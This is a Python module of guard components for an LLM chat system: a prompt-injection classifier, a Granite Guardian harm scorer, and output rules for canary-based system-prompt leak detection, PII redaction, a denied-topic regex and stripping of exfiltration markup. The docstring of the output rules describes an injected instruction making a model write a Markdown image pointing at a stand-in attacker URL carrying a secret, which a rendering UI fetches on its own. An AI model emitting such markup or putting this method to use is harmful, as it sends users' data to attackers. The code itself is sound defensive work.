"""Guard models and rules.

- InjectionGuard: classifier that scores text for prompt injection / jailbreak (default: ProtectAI DeBERTa-v3 v2).
- SafetyGuard:    IBM Granite Guardian, scores prompts or responses for harm categories.
- OutputRules:    deterministic checks on model output (canary leak, PII redaction, denied topics).
"""
from __future__ import annotations

import re
import secrets

import torch
from transformers import AutoModelForCausalLM, AutoModelForSequenceClassification, AutoTokenizer

DEFAULT_INJECTION_MODEL = "protectai/deberta-v3-base-prompt-injection-v2"
DEFAULT_SAFETY_MODEL = "ibm-granite/granite-guardian-3.2-3b-a800m"

# Names different injection classifiers use for their "safe" class.
SAFE_LABELS = ("SAFE", "BENIGN", "LEGIT", "LABEL_0")


def pick_device() -> str:
    if torch.cuda.is_available():
        return "cuda"
    if torch.backends.mps.is_available():
        return "mps"
    return "cpu"


def new_canary() -> str:
    """Random secret placed in the system prompt; seeing it in output means the prompt leaked."""
    return f"CANARY-{secrets.token_hex(6)}"


class InjectionGuard:
    """Scores text for prompt injection or jailbreak. Works with any binary or multi-class guard
    whose safe class is named in SAFE_LABELS (ProtectAI, deepset, Llama Prompt Guard 1 and 2)."""

    def __init__(self, model_name: str = DEFAULT_INJECTION_MODEL, device: str | None = None):
        self.model_name = model_name
        self.device = device or pick_device()
        self.tok = AutoTokenizer.from_pretrained(model_name)
        self.model = AutoModelForSequenceClassification.from_pretrained(model_name).to(self.device).eval()
        self.labels = {int(k): v.upper() for k, v in self.model.config.id2label.items()}
        self.safe_idx = next((i for i, l in self.labels.items() if l in SAFE_LABELS), 0)

    @torch.no_grad()
    def score(self, text: str, max_length: int = 512, stride: int = 64) -> float:
        """P(malicious) in [0, 1]. Long text is split into overlapping 512-token windows and the
        highest window score is returned, so an attack at the end of a long document is still caught."""
        enc = self.tok(
            text,
            truncation=True,
            max_length=max_length,
            stride=stride,
            return_overflowing_tokens=True,
            padding=True,
            return_tensors="pt",
        )
        enc.pop("overflow_to_sample_mapping", None)
        enc = {k: v.to(self.device) for k, v in enc.items()}
        probs = torch.softmax(self.model(**enc).logits.float(), dim=-1)
        return float((1.0 - probs[:, self.safe_idx]).max())


class SafetyGuard:
    """Content-safety classifier based on Granite Guardian.

    Granite Guardian's first generated token is "Yes" (risky) or "No" (safe), so a single forward
    pass gives the risk score P(Yes) / (P(Yes) + P(No)).
    With enabled=False nothing is loaded and every risk is 0.0 (saves ~7 GB of RAM).
    """

    def __init__(self, model_name: str = DEFAULT_SAFETY_MODEL, device: str | None = None, enabled: bool = True):
        self.enabled = enabled
        self.model_name = model_name
        if not enabled:
            return
        self.device = device or pick_device()
        dtype = torch.float16 if self.device == "mps" else torch.bfloat16
        self.tok = AutoTokenizer.from_pretrained(model_name)
        self.model = AutoModelForCausalLM.from_pretrained(model_name, torch_dtype=dtype).to(self.device).eval()
        self.yes_ids = self._first_token_ids(["Yes", " Yes", "yes"])
        self.no_ids = self._first_token_ids(["No", " No", "no"])

    def _first_token_ids(self, words):
        return sorted({self.tok.encode(w, add_special_tokens=False)[0] for w in words})

    @torch.no_grad()
    def risk(self, prompt: str, response: str | None = None, risk_name: str = "harm") -> float:
        """P(risk) in [0, 1]. Checks the assistant response if given, otherwise the user prompt.
        risk_name: harm, violence, social_bias, profanity, sexual_content, unethical_behavior, jailbreak, ..."""
        if not self.enabled:
            return 0.0
        messages = [{"role": "user", "content": prompt}]
        if response is not None:
            messages.append({"role": "assistant", "content": response})
        enc = self.tok.apply_chat_template(
            messages,
            guardian_config={"risk_name": risk_name},
            add_generation_prompt=True,
            return_tensors="pt",
            return_dict=True,
        ).to(self.device)
        probs = torch.softmax(self.model(**enc).logits[0, -1].float(), dim=-1)
        p_yes, p_no = probs[self.yes_ids].sum(), probs[self.no_ids].sum()
        return float(p_yes / (p_yes + p_no + 1e-9))


class OutputRules:
    """Fast deterministic checks on model output.

    Besides the canary, PII and denied topics, it neutralises *exfiltration markup*: an injected
    instruction can make the model write a Markdown image such as ![](https://evil.example/?d=SECRET).
    A chat UI that renders Markdown fetches that URL automatically, sending the data out with no click.
    So images and HTML tags are removed, and links or bare URLs are kept only for allowed domains.
    """

    PII_PATTERNS = {
        "EMAIL": re.compile(r"[\w.+-]+@[\w-]+\.[\w.-]+"),
        "CARD": re.compile(r"\b(?:\d[ -]?){13,16}\b"),
        "PHONE": re.compile(r"\+?\d{1,3}[ .-]?\(?\d{2,4}\)?[ .-]?\d{3,4}[ .-]?\d{3,4}\b"),
    }
    DEFAULT_DENIED = re.compile(r"\b(make a bomb|synthesi[sz]e (meth|sarin)|credit card dump)\b", re.I)
    DEFAULT_ALLOWED_DOMAINS = ("acme.example",)

    MD_IMAGE = re.compile(r"!\[[^\]]*\]\s*(\([^)]*\)|\[[^\]]*\])")                  # ![alt](url) or ![alt][ref]
    HTML_TAG = re.compile(r"<\s*/?\s*(img|iframe|script|style|a|link|object|embed|svg|form|meta|video|audio|source)\b[^>]*>", re.I)
    MD_LINK = re.compile(r"\[([^\]]*)\]\(\s*<?([^)\s>]+)>?(?:\s+[\"'][^\"']*[\"'])?\s*\)")  # [text](url "title")
    MD_REF_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*(\S+).*$", re.M)                     # [ref]: url
    URL = re.compile(r"\b(?:https?|ftp)://[^\s<>\"')\]]+|\bwww\.[^\s<>\"')\]]+", re.I)

    def __init__(self, canary: str, denied_topics: re.Pattern | None = None,
                 allowed_domains: tuple[str, ...] | None = None):
        self.canary = canary
        self.denied_topics = denied_topics or self.DEFAULT_DENIED
        self.allowed_domains = tuple(d.lower() for d in (allowed_domains or self.DEFAULT_ALLOWED_DOMAINS))

    def _allowed_url(self, url: str) -> bool:
        from urllib.parse import urlsplit
        if url.lower().startswith("www."):
            url = "https://" + url
        host = (urlsplit(url).hostname or "").lower()
        return any(host == d or host.endswith("." + d) for d in self.allowed_domains)

    def strip_exfiltration(self, text: str) -> tuple[str, list[str]]:
        reasons = []

        def sub(pattern, repl, label):
            nonlocal text
            new = pattern.sub(repl, text)
            if new != text:
                reasons.append(label)
                text = new

        sub(self.MD_IMAGE, "[image removed]", "removed markdown image")
        sub(self.HTML_TAG, "[html removed]", "removed html tag")
        sub(self.MD_LINK, lambda m: m.group(0) if self._allowed_url(m.group(2)) else f"{m.group(1)} [link removed]",
            "removed external link")
        sub(self.MD_REF_DEF, lambda m: m.group(0) if self._allowed_url(m.group(1)) else "[link removed]",
            "removed link reference")
        sub(self.URL, lambda m: m.group(0) if self._allowed_url(m.group(0)) else "[url removed]",
            "removed external url")
        return text, reasons

    def check(self, text: str) -> tuple[bool, str, list[str]]:
        """Return (allowed, cleaned_text, reasons)."""
        if self.canary in text:
            return False, "", ["system prompt leak (canary found)"]
        if self.denied_topics.search(text):
            return False, "", ["denied topic in output"]
        text, reasons = self.strip_exfiltration(text)
        for name, pat in self.PII_PATTERNS.items():
            if pat.search(text):
                text = pat.sub(f"[{name} REDACTED]", text)
                reasons.append(f"redacted {name}")
        return True, text, reasons
